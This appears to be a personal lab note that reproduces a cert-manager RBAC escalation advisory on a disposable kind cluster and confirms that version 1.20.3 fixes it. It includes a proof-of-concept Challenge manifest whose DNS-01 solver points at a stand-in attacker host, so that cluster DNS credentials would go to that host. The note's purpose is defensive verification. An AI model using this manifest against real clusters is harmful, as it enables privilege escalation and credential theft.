---
title: Topic of the day — the built-in `edit` role quietly granted ACME Challenge creation, until cert-manager 1.20.3
date: 2026-12-27
domain: daily
tags: [daily, container-orchestration]
stack: [kubernetes, cert-manager, helm, kind]
summary: cert-manager's `cert-manager-edit` ClusterRole aggregates into the built-in `edit` role, so any namespace user with ordinary edit access could create an ACME Challenge pointing at a ClusterIssuer they don't own and smuggle in their own DNS-01 solver — fixed in 1.20.3 (GHSA-8rvj-mm4h-c258). Watched the create succeed on 1.16.2 and get rejected on 1.20.3, same cluster, same binding.
source: daily-topic
env: kind v0.33.0, node image kindest/node:v1.37.0 (kubectl client v1.37.4) · Helm v4.3.3 · jetstack/cert-manager chart v1.16.2 then upgraded in place to v1.20.3
verified: 2026-12-27
duration: 25–35 min
risk: low
---

## Why this topic

[[topics]] lists Container orchestration — "Kubernetes core, workload APIs, scheduling, upgrades" — in scope, and RBAC aggregation across ClusterRoles is core API-server behavior, not a cert-manager-specific quirk. This topic also satisfies the first selection criterion ahead of novelty: it **touches an existing document directly**. [[cert-manager-onprem]] pins `CERT_MANAGER_VERSION` to a workflow that installs whatever is current at the time, but its own recorded `env` line from the last run reads `cert-manager 1.16.2` — the exact version this lab shows is vulnerable.

**cert-manager v1.20.3, released 2026-06-25**, fixes a HIGH-severity advisory, **[GHSA-8rvj-mm4h-c258](https://github.com/cert-manager/cert-manager/security/advisories/GHSA-8rvj-mm4h-c258)**, confirmed on the [v1.20.3 GitHub release](https://github.com/cert-manager/cert-manager/releases/tag/v1.20.3) and in the [1.20 release notes](https://cert-manager.io/docs/releases/release-notes/release-notes-1.20/). Quoting the release body:

> "This patch release fixes a security issue (`GHSA-8rvj-mm4h-c258`, HIGH) where the default `cert-manager-edit` aggregate ClusterRole granted namespace users permission to create ACME `Challenge` and `Order` resources directly. A user who could create a `Challenge` referencing a `ClusterIssuer` could supply attacker-controlled solver configuration while cert-manager loaded credentials from the `ClusterIssuer`'s namespace, bypassing Issuer solver selectors (`dnsZones`, `dnsNames`, `matchLabels`). With the acme-dns provider specifically, this could disclose DNS credentials to an attacker-controlled endpoint."

The six months between the fix shipping and this repository noticing it is itself the finding worth recording: nothing about this bug announced itself, and the only reason it surfaced today is that a daily-topic run happened to pick cert-manager's own stack rather than a brand-new tool.

## 30-minute lab

All commands below were run against a throwaway kind cluster (`kind create cluster --name daily-probe`, node image `kindest/node:v1.37.0`). No ACME server, DNS provider, or real certificate issuance is needed — the vulnerability lives entirely in RBAC verbs on the `Challenge`/`Order` CRDs, so the whole thing is reproducible offline.

### 1. Install the vulnerable version and grant ordinary `edit` access

```bash
kubectl create namespace cert-manager
helm repo add jetstack https://charts.jetstack.io
helm repo update jetstack

helm install cert-manager jetstack/cert-manager \
  --namespace cert-manager \
  --version v1.16.2 \
  --set crds.enabled=true \
  --wait --timeout 180s

kubectl create namespace team-a
kubectl create serviceaccount deployer -n team-a
# This is an ordinary, unremarkable grant — nothing here mentions cert-manager.
kubectl create rolebinding deployer-edit -n team-a \
  --clusterrole=edit --serviceaccount=team-a:deployer
```

`cert-manager-edit` is a separate ClusterRole, but it carries the label `rbac.authorization.k8s.io/aggregate-to-edit: "true"`, so the API server folds its rules into the built-in `edit` ClusterRole automatically. Nobody bound `cert-manager-edit` on purpose.

### 2. Verify the escalation is real, not just an RBAC claim

```bash
kubectl auth can-i create challenges.acme.cert-manager.io -n team-a \
  --as=system:serviceaccount:team-a:deployer
kubectl auth can-i create orders.acme.cert-manager.io -n team-a \
  --as=system:serviceaccount:team-a:deployer
```

Expected (observed on 1.16.2): both print `yes`.

`can-i` only reports what RBAC would allow — to confirm the API server actually accepts the object, not just the verb, create one:

```yaml title="exploit-challenge.yaml"
apiVersion: acme.cert-manager.io/v1
kind: Challenge
metadata:
  name: poc-challenge
  namespace: team-a
spec:
  authorizationURL: https://example.invalid/acme/authz/poc
  dnsName: internal.example.org
  issuerRef:
    name: some-clusterissuer-this-user-does-not-own
    kind: ClusterIssuer
    group: cert-manager.io
  key: poc-key
  token: poc-token
  type: DNS-01
  url: https://example.invalid/acme/chall/poc
  wildcard: false
  solver:
    dns01:
      acmeDNS:
        host: https://attacker-controlled.invalid
        accountSecretRef:
          name: acme-dns-creds
          key: acmedns.json
```

```bash
kubectl create -f exploit-challenge.yaml --as=system:serviceaccount:team-a:deployer -n team-a
```

Expected (observed on 1.16.2): `challenge.acme.cert-manager.io/poc-challenge created`. The `issuerRef` names a `ClusterIssuer` that was never created and the lab never configures DNS credentials for real — the create still succeeds, because the Challenge object itself is only validated for schema shape, not for whether the caller has any relationship to the Issuer it names. That gap is the bug: this low-privileged identity just planted a Challenge that would have pointed cert-manager's ACME DNS flow at `attacker-controlled.invalid`.

### 3. Upgrade and re-run the same two checks

```bash
kubectl delete challenge poc-challenge -n team-a

helm upgrade cert-manager jetstack/cert-manager \
  --namespace cert-manager \
  --version v1.20.3 \
  --set crds.enabled=true \
  --wait --timeout 180s

kubectl auth can-i create challenges.acme.cert-manager.io -n team-a \
  --as=system:serviceaccount:team-a:deployer
kubectl auth can-i create orders.acme.cert-manager.io -n team-a \
  --as=system:serviceaccount:team-a:deployer
kubectl create -f exploit-challenge.yaml --as=system:serviceaccount:team-a:deployer -n team-a
```

Expected (observed on 1.20.3): both `can-i` calls print `no`, and the create fails:

```
Error from server (Forbidden): error when creating "exploit-challenge.yaml": challenges.acme.cert-manager.io is forbidden:
User "system:serviceaccount:team-a:deployer" cannot create resource "challenges" in API group "acme.cert-manager.io" in the namespace "team-a"
```

Same `RoleBinding`, same `ServiceAccount`, no RBAC object touched between steps 1 and 3 — only the chart version changed.

### Verify the fix didn't overcorrect

The advisory states `patch`/`update` on Challenges are kept (so stuck finalizers can still be cleared) while Orders lose `patch`/`update` entirely. Both halves checked out:

```bash
kubectl auth can-i patch challenges.acme.cert-manager.io -n team-a --as=system:serviceaccount:team-a:deployer   # yes
kubectl auth can-i update challenges.acme.cert-manager.io -n team-a --as=system:serviceaccount:team-a:deployer  # yes
kubectl auth can-i patch orders.acme.cert-manager.io -n team-a --as=system:serviceaccount:team-a:deployer       # no
kubectl auth can-i update orders.acme.cert-manager.io -n team-a --as=system:serviceaccount:team-a:deployer      # no
```

This is the check with a known false pass worth writing down: checking only `create` and declaring victory would have missed that Challenge `patch`/`update` survive on purpose — a scan that flags any lingering verb on `challenges.acme.cert-manager.io` as still-vulnerable would be wrong.

### Clean up

```bash
kind delete cluster --name daily-probe
```

## Traps

**The grant is invisible at the point it matters.** Nobody runs `kubectl create rolebinding ... --clusterrole=cert-manager-edit`. They bind the built-in `edit` role — the thing every CI pipeline and every "give the app team edit access to their namespace" onboarding doc already does — and get cert-manager's ACME internals folded in as a side effect of aggregation. `kubectl describe clusterrole edit` does show the aggregated rules if you think to look, but nothing prompts you to look.

**`issuerRef` naming a nonexistent or foreign `ClusterIssuer` doesn't fail fast.** The Challenge CRD's own docs say "If the Issuer does not exist, processing will be retried" — so the create succeeds immediately and the object just sits there, which is exactly what makes it land quietly instead of erroring out where someone would notice.

**The Helm chart's `crds.enabled=true` flag matters for the upgrade path, not just the install.** Without it, `helm upgrade` leaves the 1.16.2 CRDs in place and the RBAC fix in the new ClusterRole has nothing to change — the cluster still has the old `Challenge`/`Order` CRDs, but the ClusterRole genuinely does update either way since CRDs and RBAC are separate objects; the trap is assuming the two travel together and skipping the flag out of habit from a prior chart.

## If we applied this here

[[cert-manager-onprem]] installs cert-manager with `--version "$CERT_MANAGER_VERSION"` left as a variable, but the document's own `env` line records the last real run at `cert-manager 1.16.2` — vulnerable. That document's Path A and Path B both wire a `ClusterIssuer`, and section 5 wires cert-manager to `ingress-nginx`; anyone who followed [[cert-manager-onprem]] to the letter and then separately gave a team `edit` access to their namespace (an ordinary, unremarkable grant) would have reproduced this exact escalation path, not a contrived one.

What would block fixing it for real: the document doesn't pin an exact version today, so the fix is "re-run it and record whatever version Helm resolves now" rather than a version bump — but nobody has re-run it since the version note was written, so there's no way to know from the document alone whether the live cluster it describes is still vulnerable.

## Follow-ups

- [ ] Re-run [[cert-manager-onprem]] section 1, record the `cert-manager` version Helm actually resolves today in its `env` line, and confirm it is ≥ 1.20.3 📅 2027-01-10

## Related

[[topics]] — why this topic was selected.
[[cert-manager-onprem]] — the install document whose recorded version is the one this lab found vulnerable.
[[2026-12-19-cert-manager-1-22-ecdsa-default-curve]] — the other cert-manager daily topic this month; that one is about a crypto default, this one is about RBAC aggregation — different mechanism, same tool.
[[2026-12-08-argocd-rollback-rbac]] — same shape of trap: a capability granted through RBAC aggregation/defaults that nobody bound on purpose.
